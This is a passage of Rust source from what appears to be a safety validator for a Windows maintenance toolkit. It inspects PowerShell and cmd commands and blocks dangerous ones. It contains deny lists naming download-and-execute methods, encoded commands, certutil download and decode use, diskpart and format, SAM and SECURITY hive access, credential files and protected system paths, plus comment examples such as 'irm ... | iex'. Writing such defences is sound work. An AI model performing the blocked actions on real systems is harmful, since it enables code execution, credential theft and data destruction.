            if matches!(stem, "chkdsk" | "compact" | "cleanmgr" | "optimize-vhd")
                && !arg_lowers.iter().any(|a| a == "/?" || a == "/verifyonly")
            {
                *requires_confirm = true;
            }
        }
        other => {
            if other.starts_with("set-net")
                || other.starts_with("remove-net")
                || other.starts_with("disable-net")
                || other.starts_with("new-netfirewall")
                || other.starts_with("remove-windows")
                || other.starts_with("disable-windows")
            {
                *requires_confirm = true;
            }
        }
    }

    // Recursively inspect any script blocks `{ ... }` or parenthesized expressions `( ... )` in args.
    for arg in args {
        match arg {
            Token::Block(inner) => {
                // Only `bcdedit` accepts braced identifiers such as `{current}`, `{bootmgr}`, `{GUID}`.
                if stem == "bcdedit" && is_bcdedit_brace_identifier(inner) {
                    continue;
                }
                inspect_script_block(
                    stem,
                    inner,
                    kit_root,
                    requires_confirm,
                    heavy_timeout,
                    depth + 1,
                )?;
            }
            Token::Paren(inner) => {
                inspect_paren_expression(
                    inner,
                    kit_root,
                    requires_confirm,
                    heavy_timeout,
                    depth + 1,
                )?;
            }
            _ => {}
        }
    }

    Ok(StageAuditInfo { produced_paths })
}

fn is_bcdedit_brace_identifier(inner: &[Token]) -> bool {
    if inner.len() != 1 {
        return false;
    }
    let Token::Word {
        value,
        quoted: QuoteKind::Unquoted,
        ..
    } = &inner[0]
    else {
        return false;
    };
    !value.is_empty()
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_'))
}

fn has_ternary_operator(stage: &[&Token], is_piped_in: bool) -> bool {
    let mut saw_question = false;
    for (idx, tok) in stage.iter().enumerate() {
        if let Token::Word {
            raw,
            quoted: QuoteKind::Unquoted,
            ..
        } = tok
        {
            if raw == "?" && !(idx == 0 && is_piped_in) {
                saw_question = true;
            } else if saw_question && raw == ":" {
                return true;
            }
        }
    }
    false
}

fn inspect_paren_expression(
    inner: &[Token],
    kit_root: Option<&Path>,
    requires_confirm: &mut bool,
    heavy_timeout: &mut bool,
    depth: usize,
) -> Result<(), String> {
    if depth > 8 {
        return Err("命令嵌套层级过深，默认拒绝执行".into());
    }
    if inner.is_empty() {
        return Ok(());
    }
    check_stage_tokens_global(inner, kit_root)?;

    // Split on `;` and `|`. Any stage > 0 in a pipeline MUST pass full `inspect_stage`
    // (blocks `('calc' | iex)` and `(1 | ForEach-Object { cmd /c ... })`).
    for statement in split_tokens(inner, |t| matches!(t, Token::Semicolon)) {
        if statement.is_empty() {
            continue;
        }
        let stages = split_tokens(statement, |t| matches!(t, Token::Pipe));
        if stages.iter().any(|s| s.is_empty()) {
            return Err("括号内管道符号 | 两侧缺少有效表达式".into());
        }
        let mut upstream_paths: Vec<(String, QuoteKind)> = Vec::new();
        let mut upstream_implicit = false;

        for (stage_idx, stage) in stages.iter().enumerate() {
            let stage_refs: Vec<&Token> = stage.iter().collect();
            if has_ternary_operator(&stage_refs, stage_idx > 0) {
                return Err("Windows PowerShell 5.1 不支持三元运算符 ? :".into());
            }
            let treat_as_value = stage_idx == 0 && is_pure_value_stage(stage);
            if treat_as_value {
                // Still recursively inspect every nested `Paren` and `Block` inside the expression
                // (blocks `($true -or (irm ... | iex))` and `($a + (cmd /c whoami))`).
                for tok in *stage {
                    match tok {
                        Token::Paren(sub) => {
                            inspect_paren_expression(
                                sub,
                                kit_root,
                                requires_confirm,
                                heavy_timeout,
                                depth + 1,
                            )?;
                        }
                        Token::Block(sub) => {
                            inspect_token_stream(
                                sub,
                                kit_root,
                                requires_confirm,
                                heavy_timeout,
                                depth + 1,
                            )?;
                        }
                        Token::Word { value, quoted, .. } => {
                            upstream_paths.push((value.clone(), *quoted));
                        }
                        _ => {}
                    }
                }
                if upstream_paths.is_empty() {
                    upstream_implicit = true;
                }
            } else {
                let info = inspect_stage(
                    stage,
                    stage_idx > 0,
                    &upstream_paths,
                    upstream_implicit,
                    kit_root,
                    requires_confirm,
                    heavy_timeout,
                    depth + 1,
                )?;
                if let Some(source) = info.produced_paths {
                    if source.is_empty() {
                        upstream_implicit = true;
                    } else {
                        upstream_paths.extend(source);
                    }
                }
            }
        }
    }
    Ok(())
}

/// Returns `true` only when stage 0 of a parenthesized expression begins with a literal, variable,
/// or numeric expression rather than a command head.
fn is_pure_value_stage(stage: &[Token]) -> bool {
    match stage.first() {
        Some(Token::Word { value, quoted, raw }) => {
            if *quoted != QuoteKind::Unquoted {
                return true;
            }
            if raw.starts_with('[') {
                return false;
            }
            value.starts_with('$')
                || value.chars().next().is_some_and(|c| c.is_ascii_digit())
                || matches!(value.to_ascii_lowercase().as_str(), "-not" | "!")
        }
        _ => false,
    }
}

fn inspect_script_block(
    host_cmd: &str,
    inner: &[Token],
    kit_root: Option<&Path>,
    requires_confirm: &mut bool,
    heavy_timeout: &mut bool,
    depth: usize,
) -> Result<(), String> {
    if inner.is_empty() {
        return Ok(());
    }
    check_stage_tokens_global(inner, kit_root)?;

    let is_filter_cmd = matches!(
        host_cmd,
        "where-object"
            | "where"
            | "?"
            | "select-object"
            | "select"
            | "sort-object"
            | "sort"
            | "group-object"
    );
    if is_filter_cmd && is_simple_filter_expression(inner) {
        return Ok(());
    }

    inspect_token_stream(inner, kit_root, requires_confirm, heavy_timeout, depth)
}

fn is_simple_filter_expression(tokens: &[Token]) -> bool {
    let Some(Token::Word { raw, .. }) = tokens.first() else {
        return false;
    };
    let r = raw.to_ascii_lowercase();
    if !(r.starts_with("$_.") || r == "$_" || r.starts_with("$psitem") || r == "-not" || r == "!") {
        return false;
    }
    for (idx, tok) in tokens.iter().enumerate() {
        match tok {
            Token::Word { raw, quoted, .. } => {
                if *quoted == QuoteKind::Unquoted {
                    if raw.contains("::") {
                        return false;
                    }
                    // Reject ANY method call (`$_.Delete(...)`, `$_.Invoke(...)`, etc.) inside filter blocks!
                    if raw.contains('.') && matches!(tokens.get(idx + 1), Some(Token::Paren(_))) {
                        return false;
                    }
                }
            }
            Token::Paren(inner) => {
                if !is_simple_filter_expression(inner) {
                    return false;
                }
            }
            Token::Pipe | Token::Semicolon | Token::Redirect { .. } | Token::Block(_) => {
                return false;
            }
        }
    }
    true
}

fn is_dangerous_member_name(name_lower: &str) -> bool {
    matches!(
        name_lower,
        "invoke"
            | "invokereturnasis"
            | "create"
            | "createnestedpipeline"
            | "createpipeline"
            | "addscript"
            | "addcommand"
            | "delete"
            | "move"
            | "moveto"
            | "copyto"
            | "replace"
            | "writealltext"
            | "writeallbytes"
            | "appendalltext"
            | "downloadstring"
            | "downloadfile"
            | "downloaddata"
            | "openread"
            | "frombase64string"
            | "gettype"
            | "getmethod"
            | "getfield"
            | "getproperty"
            | "load"
            | "loadfrom"
            | "start"
            | "kill"
            | "exec"
            | "shellexecute"
            | "expandstring"
    )
}

fn check_stage_tokens_global(tokens: &[Token], kit_root: Option<&Path>) -> Result<(), String> {
    for (idx, tok) in tokens.iter().enumerate() {
        match tok {
            Token::Word { raw, value, quoted } => {
                let raw_lower = raw.to_ascii_lowercase();
                let val_lower = value.to_ascii_lowercase();

                if *quoted != QuoteKind::Single {
                    for forbidden_meta in [
                        "$executioncontext",
                        "$myinvocation",
                        "$host",
                        "invokecommand",
                        "expandstring",
                        "scriptblock",
                        "runspace",
                        "nestedpipeline",
                    ] {
                        if raw_lower.contains(forbidden_meta) || val_lower.contains(forbidden_meta)
                        {
                            return Err("禁止调用运行时反射、宿主对象或脚本块求值接口".into());
                        }
                    }

                    // Direct method calls on variables and parenthesized expressions are
                    // outside the supported grammar, regardless of the method's name.
                    if *quoted == QuoteKind::Unquoted
                        && matches!(tokens.get(idx + 1), Some(Token::Paren(_)))
                        && let Some((_, member)) = raw_lower.rsplit_once('.')
                        && (raw_lower.starts_with(['$', '.']) || is_dangerous_member_name(member))
                    {
                        return Err("禁止直接调用对象方法或反射接口".into());
                    }

                    if *quoted == QuoteKind::Unquoted && contains_dangerous_type_literal(&raw_lower)
                    {
                        return Err("禁止直接引用 .NET / WMI / ScriptBlock 类型字面量".into());
                    }

                    if *quoted == QuoteKind::Unquoted
                        && matches!(
                            raw_lower.as_str(),
                            "-enc" | "-encodedcommand" | "-ec" | "/enc"
                        )
                    {
                        return Err("禁止在命令参数中使用编码命令参数 -EncodedCommand".into());
                    }
                }

                if is_kit_secret_path(value, kit_root, *quoted) {
                    return Err("禁止访问工具包敏感配置与凭据目录".into());
                }
            }
            Token::Block(inner) | Token::Paren(inner) => {
                check_stage_tokens_global(inner, kit_root)?;
            }
            Token::Pipe | Token::Semicolon | Token::Redirect { .. } => {}
        }
    }
    Ok(())
}

fn contains_dangerous_type_literal(raw_lower: &str) -> bool {
    let bytes = raw_lower.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'['
            && let Some(end_rel) = raw_lower[i + 1..].find(']')
        {
            let inside = &raw_lower[i + 1..i + 1 + end_rel];
            if inside.contains('.')
                && inside
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '+' | '`'))
            {
                return true;
            }
            if matches!(
                inside,
                "scriptblock"
                    | "type"
                    | "ref"
                    | "adsi"
                    | "wmi"
                    | "wmiclass"
                    | "wmisearcher"
                    | "psobject"
                    | "runspace"
                    | "powershell"
                    | "assembly"
                    | "convert"
                    | "marshal"
                    | "environment"
                    | "console"
                    | "diagnostics"
                    | "reflection"
            ) {
                return true;
            }
            i = i + 2 + end_rel;
            continue;
        }
        i += 1;
    }
    false
}

fn inspect_and_strip_redirections<'a>(
    stage: &'a [Token],
    kit_root: Option<&Path>,
    requires_confirm: &mut bool,
) -> Result<Vec<&'a Token>, String> {
    let mut out = Vec::with_capacity(stage.len());
    let mut i = 0usize;
    while i < stage.len() {
        if let Token::Redirect { op } = &stage[i] {
            if op.contains('&') {
                i += 1;
                continue;
            }
            let Some(target) = stage.get(i + 1) else {
                return Err("重定向运算符缺少目标路径".into());
            };
            let Token::Word { value, quoted, .. } = target else {
                return Err("重定向目标必须是明确的路径或 $null".into());
            };
            if !value.eq_ignore_ascii_case("$null") {
                check_backup_write_target_path(value, *quoted, kit_root)?;
                *requires_confirm = true;
            }
            i += 2;
            continue;
        }
        out.push(&stage[i]);
        i += 1;
    }
    Ok(out)
}

fn command_basename(lower: &str) -> &str {
    lower
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(lower)
        .trim_matches('"')
}

fn collect_arg_words(args: &[&Token]) -> Vec<String> {
    args.iter()
        .filter_map(|t| match t {
            Token::Word { value, .. } => Some(value.clone()),
            _ => None,
        })
        .collect()
}

/// Extracts candidate path arguments together with their quote kind.
/// Handles `-Path`, `-LiteralPath`, `-Destination`, `-FilePath` (both space-separated and
/// colon-attached `-Path:"..."`), comma-separated lists, and positional paths.
fn extract_path_arguments(args: &[&Token]) -> Vec<(String, QuoteKind)> {
    let mut paths = Vec::new();
    let mut i = 0usize;
    let mut expect_path_value = false;
    while i < args.len() {
        if let Token::Word { raw, value, quoted } = args[i] {
            let lower = value.to_ascii_lowercase();
            if *quoted == QuoteKind::Unquoted && lower.starts_with(is_ps_dash) {
                let lower = format!("-{}", &lower[lower.chars().next().unwrap().len_utf8()..]);
                // Split colon-attached arguments like `-Path:"C:\Windows\WinSxS\*"`.
                if let Some((flag_name, _)) = lower.split_once(':') {
                    if is_path_flag(flag_name)
                        && let (Some((_, attached_val)), Some((_, raw_val))) =
                            (value.split_once(':'), raw.split_once(':'))
                        && !attached_val.is_empty()
                    {
                        let quote = if raw_val.starts_with('\'') && raw_val.ends_with('\'') {
                            QuoteKind::Single
                        } else {
                            QuoteKind::Double
                        };
                        push_path_value(attached_val, quote, &mut paths);
                    }
                    expect_path_value = false;
                    i += 1;
                    continue;
                }
                if is_path_flag(&lower) {
                    expect_path_value = true;
                } else if is_non_path_value_flag(&lower) {
                    // Only flags that actually consume a space-separated value advance `i += 1`.
                    // Switch flags (`-Confirm`, `-WhatIf`, `-Force`, `-Recurse`) NEVER consume the next token.
                    if i + 1 < args.len() {
                        i += 1;
                    }
                    expect_path_value = false;
                } else {
                    expect_path_value = false;
                }
                i += 1;
                continue;
            }
            if expect_path_value || !value.is_empty() {
                push_path_value(value, *quoted, &mut paths);
            }
            expect_path_value = false;
        }
        i += 1;
    }
    paths
}

fn is_path_flag(flag_lower: &str) -> bool {
    matches!(
        flag_lower,
        "-path" | "-pa" | "-literalpath" | "-lp" | "-lit" | "-destination" | "-dest" | "-filepath"
    )
}

fn is_non_path_value_flag(flag_lower: &str) -> bool {
    matches!(
        flag_lower,
        "-erroraction"
            | "-ea"
            | "-warningaction"
            | "-wa"
            | "-informationaction"
            | "-ia"
            | "-include"
            | "-exclude"
            | "-filter"
            | "-encoding"
            | "-value"
            | "-newname"
            | "-depth"
            | "-outvariable"
            | "-ov"
            | "-errorvariable"
            | "-ev"
    )
}

fn push_path_value(raw: &str, quoted: QuoteKind, out: &mut Vec<(String, QuoteKind)>) {
    if quoted == QuoteKind::Unquoted && raw.contains(',') {
        for part in raw.split(',') {
            let p = part.trim();
            if !p.is_empty() {
                out.push((p.to_owned(), quoted));
            }
        }
    } else if !raw.trim().is_empty() {
        out.push((raw.to_owned(), quoted));
    }
}

/// Normalizes slashes, PowerShell provider prefixes (`FileSystem::`), Win32 verbatim/device
/// prefixes (`\\?\`, `\\.\`, `\??\`), and collapses `.` segments. Rejects `..` traversal.
fn canonicalize_windows_path(raw: &str) -> Result<String, String> {
    let mut s = raw.trim().trim_matches(['"', '\'']).to_owned();
    // Strip PowerShell provider prefix (`FileSystem::`, `Microsoft.PowerShell.Core\FileSystem::`, etc.)
    if let Some((_, rest)) = s.split_once("::") {
        s = rest.to_owned();
    }
    s = s.replace('/', "\\");
    // Strip Windows verbatim/device prefixes (`\\?\`, `\\.\`, `\??\`, `\\?\UNC\`)
    for prefix in [r"\\?\UNC\", r"\\?\unc\"] {
        if s.starts_with(prefix) {
            s = format!(r"\\{}", &s[prefix.len()..]);
            break;
        }
    }
    for prefix in [r"\\?\", r"\\.\", r"\??\"] {
        if let Some(rest) = s.strip_prefix(prefix) {
            s = rest.to_owned();
            break;
        }
    }

    let is_unc = s.starts_with(r"\\");
    let body = if is_unc { &s[2..] } else { s.as_str() };
    let mut segs: Vec<&str> = Vec::new();
    let leading_slash = !is_unc && body.starts_with('\\');

    for seg in body.split('\\') {
        if seg.is_empty() || seg == "." {
            continue;
        }
        if seg == ".." {
            return Err("目标路径禁止包含 .. 上级目录穿越".into());
        }
        segs.push(seg);
    }

    let joined = segs.join("\\");
    if is_unc {
        Ok(format!(r"\\{joined}"))
    } else if leading_slash {
        Ok(format!(r"\{joined}"))
    } else {
        Ok(joined)
    }
}

fn check_destructive_target_path(
    raw: &str,
    quoted: QuoteKind,
    kit_root: Option<&Path>,
    is_rename: bool,
) -> Result<(), String> {
    check_target_path_inner(raw, quoted, kit_root, is_rename, false)
}

fn check_backup_write_target_path(
    raw: &str,
    quoted: QuoteKind,
    kit_root: Option<&Path>,
) -> Result<(), String> {
    check_target_path_inner(raw, quoted, kit_root, false, true)
}

fn check_target_path_inner(
    raw: &str,
    quoted: QuoteKind,
    kit_root: Option<&Path>,
    is_rename: bool,
    allow_kit_artifacts: bool,
) -> Result<(), String> {
    let trimmed = raw.trim().trim_matches(['"', '\'']);
    if trimmed.is_empty() {
        return Err("删除或修改目标路径不能为空".into());
    }

    let mut norm = canonicalize_windows_path(trimmed)?;
    if norm.is_empty() {
        return Err(format!("命中盘根或空路径删除红线（{trimmed}）"));
    }

    let blocked_in_kit = is_inside_kit_root(&norm, kit_root)
        && !(allow_kit_artifacts && is_inside_kit_artifacts(&norm, kit_root));
    if is_kit_secret_path(&norm, kit_root, quoted) || blocked_in_kit {
        return Err("禁止删除或修改工具包自身目录与凭据文件".into());
    }

    // Only expand `$` variables when PowerShell would expand them (not inside single quotes).
    if quoted != QuoteKind::Single && norm.contains('$') {
        norm = expand_safe_env_prefix(&norm)?;
        if norm.contains('$') {
            return Err("删除路径包含未解析变量，存在误删根目录风险".into());
        }
    }
    if quoted != QuoteKind::Single && has_percent_env_token(&norm) {
        norm = expand_safe_percent_env_prefix(&norm)?;
        if has_percent_env_token(&norm) {
            return Err("删除路径包含未解析环境变量，存在误删根目录风险".into());
        }
    }

    // Re-canonicalize after env expansion and re-check kit root!
    norm = canonicalize_windows_path(&norm)?;
    let blocked_in_kit = is_inside_kit_root(&norm, kit_root)
        && !(allow_kit_artifacts && is_inside_kit_artifacts(&norm, kit_root));
    if is_kit_secret_path(&norm, kit_root, quoted) || blocked_in_kit {
        return Err("禁止删除或修改工具包自身目录与凭据文件".into());
    }

    let lower = norm.to_ascii_lowercase();
    // Inspect raw segments BEFORE stripping trailing `*` so patterns like `C:\Windows\Sys*`
    // and `C:\Win*` are caught before canonical prefix matching.
    let raw_without_drive = if lower.len() >= 2 && lower.as_bytes()[1] == b':' {
        &lower[2..]
    } else {
        lower.as_str()
    };
    let raw_segs: Vec<&str> = raw_without_drive
        .trim_matches('\\')
        .split('\\')
        .filter(|s| !s.is_empty())
        .collect();
    let has_glob = |seg: &str| seg.contains('*') || seg.contains('?') || seg.contains('[');
    if !raw_segs.is_empty() {
        if has_glob(raw_segs[0]) {
            return Err(format!("禁止在盘根一级目录使用通配符删除（{trimmed}）"));
        }
        if raw_segs.len() >= 2 && raw_segs[..raw_segs.len() - 1].iter().any(|s| has_glob(s)) {
            return Err(format!(
                "禁止在路径中间目录使用通配符或字符集匹配（{trimmed}）"
            ));
        }
        if raw_segs.len() == 2
            && matches!(
                raw_segs[0],
                "windows" | "users" | "program files" | "program files (x86)" | "programdata"
            )
            && has_glob(raw_segs[1])
        {
            return Err(format!("禁止在系统根目录下使用通配符删除（{trimmed}）"));
        }
    }

    let stripped_wild = lower.trim_end_matches(['\\', '*']).trim_end_matches('\\');

    // Reject bare wildcard, relative current-dir wildcard, or drive root (`C:`, `C:\`, `C:\*`, `\`, `*`).
    if stripped_wild.is_empty()
        || stripped_wild == "."
        || stripped_wild == "?"
        || (stripped_wild.len() == 2 && stripped_wild.as_bytes()[1] == b':')
    {
        return Err(format!("命中盘根或通配符删除红线（{trimmed}）"));
    }

    let path_without_drive = if stripped_wild.len() >= 2 && stripped_wild.as_bytes()[1] == b':' {
        &stripped_wild[2..]
    } else {
        stripped_wild
    };
    let path_with_slash = if path_without_drive.starts_with('\\') {
        path_without_drive.to_owned()
    } else {
        format!("\\{path_without_drive}")
    };

    let segs: Vec<&str> = path_with_slash
        .split('\\')
        .filter(|s| !s.is_empty())
        .collect();
    if segs.is_empty() {
        return Err(format!("命中盘根删除红线（{trimmed}）"));
    }

    // Forbidden critical system files & VM/WSL virtual disks (SKILL.md:17).
    let leaf = segs[segs.len() - 1];
    if matches!(leaf, "hiberfil.sys" | "pagefile.sys" | "swapfile.sys")
        || leaf.ends_with(".vmdk")
        || leaf.ends_with(".vdi")
        || leaf.ends_with(".vhdx")
    {
        return Err(format!(
            "禁止直接删除系统分页/休眠文件或虚拟磁盘镜像（{leaf}）"
        ));
    }

    // Exact or subtree protected system directories (including SKILL.md:17 items).
    const PROTECTED_SUBTREES: &[(&str, &str)] = &[
        ("\\windows\\winsxs", r"C:\Windows\WinSxS"),
        (
            "\\windows\\system32\\driverstore",
            r"C:\Windows\System32\DriverStore",
        ),
        ("\\windows\\system32", r"C:\Windows\System32"),
        ("\\windows\\syswow64", r"C:\Windows\SysWOW64"),
        ("\\windows\\installer", r"C:\Windows\Installer"),
        ("\\windows\\prefetch", r"C:\Windows\Prefetch"),
        ("\\windows\\boot", r"C:\Windows\Boot"),
        ("\\windows.old", r"C:\Windows.old"),
        ("\\$windows.~bt", r"C:\$WINDOWS.~BT"),
        ("\\$winreagent", r"C:\$WinREAgent"),
        (
            "\\programdata\\package cache",
            r"C:\ProgramData\Package Cache",
        ),
        (
            "\\program files\\windowsapps",
            r"C:\Program Files\WindowsApps",
        ),
        ("\\system volume information", "System Volume Information"),
        ("\\$recycle.bin", "$Recycle.Bin"),
        ("\\efi", "EFI"),
        ("\\boot", "Boot"),
    ];
    for (prefix, display) in PROTECTED_SUBTREES {
        if path_with_slash == *prefix || path_with_slash.starts_with(&format!("{prefix}\\")) {
            return Err(format!("命中系统核心目录删除红线（{display}），已跳过执行"));
        }
    }

    // Exact protected broad roots.
    const PROTECTED_EXACT_ROOTS: &[(&str, &str)] = &[
        ("\\windows", r"C:\Windows"),
        ("\\users", r"C:\Users"),
        ("\\program files", r"C:\Program Files"),
        ("\\program files (x86)", r"C:\Program Files (x86)"),
        ("\\programdata", r"C:\ProgramData"),
    ];
    for (exact, display) in PROTECTED_EXACT_ROOTS {
        if path_with_slash == *exact {
            return Err(format!("禁止直接删除系统根级目录（{display}）"));
        }
    }
    // `Rename-Item C:\Windows\SoftwareDistribution SoftwareDistribution.old` is a standard Windows Update repair,
    // while directly deleting the whole `SoftwareDistribution` root remains blocked.
    if !is_rename && path_with_slash == "\\windows\\softwaredistribution" {
        return Err(
            "禁止直接删除 C:\\Windows\\SoftwareDistribution 整目录，请仅清理其 Download 子目录或使用 Rename-Item 重命名备份"
                .into(),
        );
    }

    // Protect user profile root, personal data roots, and AppData critical directories (SKILL.md:17).
    if let Some(after_users) = path_with_slash.strip_prefix("\\users\\") {
        let user_segs: Vec<&str> = after_users.split('\\').filter(|s| !s.is_empty()).collect();
        if user_segs.len() <= 1 {
            return Err("禁止删除机主用户根目录".into());
        }
        if user_segs.len() == 2
            && matches!(
                user_segs[1],
                "desktop"
                    | "documents"
                    | "pictures"
                    | "videos"
                    | "music"
                    | "downloads"
                    | "onedrive"
                    | "appdata"
                    | "favorites"
                    | "contacts"
            )
        {
            return Err(format!(
                "禁止整目录删除机主个人数据目录（{}）",
                user_segs[1]
            ));
        }
        if user_segs.len() == 3
            && user_segs[1] == "appdata"
            && matches!(user_segs[2], "local" | "roaming" | "locallow")
        {
            return Err(format!(
                "禁止整目录清空 AppData\\{}，请限定到具体缓存子目录",
                user_segs[2]
            ));
        }
        if user_segs.len() == 4
            && user_segs[1] == "appdata"
            && user_segs[2] == "local"
            && matches!(user_segs[3], "programs" | "packages")
        {
            return Err(format!(
                "禁止整目录删除 AppData\\Local\\{}，请改用官方卸载或限定具体缓存子目录",
                user_segs[3]
            ));
        }
    }

    Ok(())
}

fn has_percent_env_token(path: &str) -> bool {
    let bytes = path.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && let Some(end_rel) = path[i + 1..].find('%')
        {
            let name = &path[i + 1..i + 1 + end_rel];
            if !name.is_empty()
                && name
                    .chars()
                    .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '(' | ')' | ' '))
            {
                return true;
            }
            i = i + 2 + end_rel;
            continue;
        }
        i += 1;
    }
    false
}

fn expand_safe_env_prefix(path: &str) -> Result<String, String> {
    const SAFE_ENVS: &[(&str, &str)] = &[
        ("$env:temp", r"C:\Users\CurrentUser\AppData\Local\Temp"),
        ("$env:tmp", r"C:\Users\CurrentUser\AppData\Local\Temp"),
        ("${env:temp}", r"C:\Users\CurrentUser\AppData\Local\Temp"),
        ("${env:tmp}", r"C:\Users\CurrentUser\AppData\Local\Temp"),
        ("$env:localappdata", r"C:\Users\CurrentUser\AppData\Local"),
        ("${env:localappdata}", r"C:\Users\CurrentUser\AppData\Local"),
        ("$env:appdata", r"C:\Users\CurrentUser\AppData\Roaming"),
        ("${env:appdata}", r"C:\Users\CurrentUser\AppData\Roaming"),
        ("$env:userprofile", r"C:\Users\CurrentUser"),
        ("${env:userprofile}", r"C:\Users\CurrentUser"),
        ("$env:windir", r"C:\Windows"),
        ("${env:windir}", r"C:\Windows"),
        ("$env:systemroot", r"C:\Windows"),
        ("${env:systemroot}", r"C:\Windows"),
        ("$env:programdata", r"C:\ProgramData"),
        ("${env:programdata}", r"C:\ProgramData"),
        ("$env:allusersprofile", r"C:\ProgramData"),
        ("${env:allusersprofile}", r"C:\ProgramData"),
        ("$env:programfiles", r"C:\Program Files"),
        ("${env:programfiles}", r"C:\Program Files"),
        ("${env:programfiles(x86)}", r"C:\Program Files (x86)"),
        ("$env:public", r"C:\Users\Public"),
        ("${env:public}", r"C:\Users\Public"),
        ("$env:systemdrive", r"C:"),
        ("${env:systemdrive}", r"C:"),
    ];

    let lower = path.to_ascii_lowercase();
    for (prefix, replacement) in SAFE_ENVS {
        if lower.starts_with(prefix) {
            let rest = &path[prefix.len()..];
            if rest.is_empty() || rest.starts_with('\\') {
                return Ok(format!("{replacement}{rest}"));
            }
        }
    }
    Err("删除路径包含未在安全白名单内的 PowerShell 变量".into())
}

fn expand_safe_percent_env_prefix(path: &str) -> Result<String, String> {
    const SAFE_ENVS: &[(&str, &str)] = &[
        ("%temp%", r"C:\Users\CurrentUser\AppData\Local\Temp"),
        ("%tmp%", r"C:\Users\CurrentUser\AppData\Local\Temp"),
        ("%localappdata%", r"C:\Users\CurrentUser\AppData\Local"),
        ("%appdata%", r"C:\Users\CurrentUser\AppData\Roaming"),
        ("%userprofile%", r"C:\Users\CurrentUser"),
        ("%windir%", r"C:\Windows"),
        ("%systemroot%", r"C:\Windows"),
        ("%programdata%", r"C:\ProgramData"),
        ("%allusersprofile%", r"C:\ProgramData"),
        ("%programfiles%", r"C:\Program Files"),
        ("%programfiles(x86)%", r"C:\Program Files (x86)"),
        ("%public%", r"C:\Users\Public"),
        ("%systemdrive%", r"C:"),
    ];

    let lower = path.to_ascii_lowercase();
    for (prefix, replacement) in SAFE_ENVS {
        if lower.starts_with(prefix) {
            let rest = &path[prefix.len()..];
            if rest.is_empty() || rest.starts_with('\\') {
                return Ok(format!("{replacement}{rest}"));
            }
        }
    }
    Err("删除路径包含未在安全白名单内的环境变量".into())
}

fn is_kit_secret_path(candidate: &str, kit_root: Option<&Path>, _quoted: QuoteKind) -> bool {
    let norm = match canonicalize_windows_path(candidate) {
        Ok(p) => p.to_ascii_lowercase(),
        Err(_) => {
            // Contains `..`: check raw lowercased string conservatively.
            let raw = candidate
                .trim()
                .trim_matches(['"', '\''])
                .replace('/', "\\")
                .to_ascii_lowercase();
            return raw.contains(".state")
                || raw.contains("auth.json")
                || raw.contains("identity.json")
                || raw.contains("config");
        }
    };
    if norm.contains("\\.state\\")
        || norm.ends_with("\\.state")
        || norm == ".state"
        || norm.starts_with(".state\\")
        || norm.contains("\\data\\config")
        || norm.starts_with("data\\config")
        || norm.ends_with("\\auth.json")
        || norm == "auth.json"
        || norm.ends_with("\\identity.json")
        || norm == "identity.json"
    {
        return true;
    }
    if let Some(root) = kit_root {
        let root_str = cst_os::strip_windows_verbatim_prefix(root)
            .to_string_lossy()
            .replace('/', "\\")
            .trim_end_matches('\\')
            .to_ascii_lowercase();
        if !root_str.is_empty()
            && (norm.starts_with(&format!("{root_str}\\data\\config"))
                || norm.starts_with(&format!("{root_str}\\.state")))
        {
            return true;
        }
    }
    false
}

fn is_inside_kit_root(candidate: &str, kit_root: Option<&Path>) -> bool {
    let Some(root) = kit_root else {
        return false;
    };
    let root_str = cst_os::strip_windows_verbatim_prefix(root)
        .to_string_lossy()
        .replace('/', "\\")
        .trim_end_matches('\\')
        .to_ascii_lowercase();
    if root_str.is_empty() {
        return false;
    }
    let norm = canonicalize_windows_path(candidate)
        .unwrap_or_else(|_| candidate.replace('/', "\\"))
        .trim_end_matches(['\\', '*'])
        .to_ascii_lowercase();
    norm == root_str || norm.starts_with(&format!("{root_str}\\"))
}

fn is_inside_kit_artifacts(candidate: &str, kit_root: Option<&Path>) -> bool {
    let Some(root) = kit_root else {
        return false;
    };
    let root_str = cst_os::strip_windows_verbatim_prefix(root)
        .to_string_lossy()
        .replace('/', "\\")
        .trim_end_matches('\\')
        .to_ascii_lowercase();
    if root_str.is_empty() {
        return false;
    }
    let Ok(norm) = canonicalize_windows_path(candidate) else {
        return false;
    };
    let lower = norm.trim_end_matches('\\').to_ascii_lowercase();
    lower.starts_with(&format!("{root_str}\\artifacts\\"))
}

fn is_sensitive_hive_backup_key(raw: &str) -> bool {
    let trimmed = raw
        .trim()
        .trim_matches(['"', '\''])
        .trim_end_matches('\\')
        .to_ascii_lowercase();
    let stripped = trimmed
        .strip_prefix("hklm\\")
        .or_else(|| trimmed.strip_prefix("hkey_local_machine\\"))
        .unwrap_or(trimmed.as_str());
    matches!(stripped, "sam" | "security" | "system")
        || stripped.starts_with("sam\\")
        || stripped.starts_with("security\\")
        || stripped.starts_with("system\\currentcontrolset\\control\\lsa")
}

/// Tokenized plan-time redline validation for copy-only `cmd` steps.
fn inspect_cmd_redlines(command: &str, kit_root: Option<&Path>) -> Result<(), String> {
    let trimmed = command.trim();
    if trimmed.is_empty() {
        return Err("命令不能为空".into());
    }
    let tokens = split_cmd_tokens(trimmed);
    if tokens.is_empty() {
        return Err("命令不能为空".into());
    }
    let lowers: Vec<String> = tokens.iter().map(|t| t.to_ascii_lowercase()).collect();

    // Check every command segment split on `&`, `&&`, `||`, `|`.
    for segment in lowers.split(|t| matches!(t.as_str(), "&" | "&&" | "||" | "|")) {
        let Some(head) = segment.first() else {
            continue;
        };
        let basename = command_basename(head);
        let stem = basename
            .strip_suffix(".exe")
            .or_else(|| basename.strip_suffix(".com"))
            .unwrap_or(basename);
        let args = &segment[1..];

        match stem {
            "diskpart" => return Err("命中高危磁盘破坏红线（diskpart）".into()),
            "format" => return Err("命中高危磁盘格式化红线（format）".into()),
            "bcdedit" => {
                if args.iter().any(|a| {
                    a == "/delete"
                        || a == "/import"
                        || a == "/createstore"
                        || a == "testsigning"
                        || a == "nointegritychecks"
                }) {
                    return Err("命中启动配置删除红线（bcdedit）".into());
                }
            }
            "certutil" => {
                if args.iter().any(|a| {
                    a.contains("urlcache")
                        || a.contains("decode")
                        || a.contains("http://")
                        || a.contains("https://")
                }) {
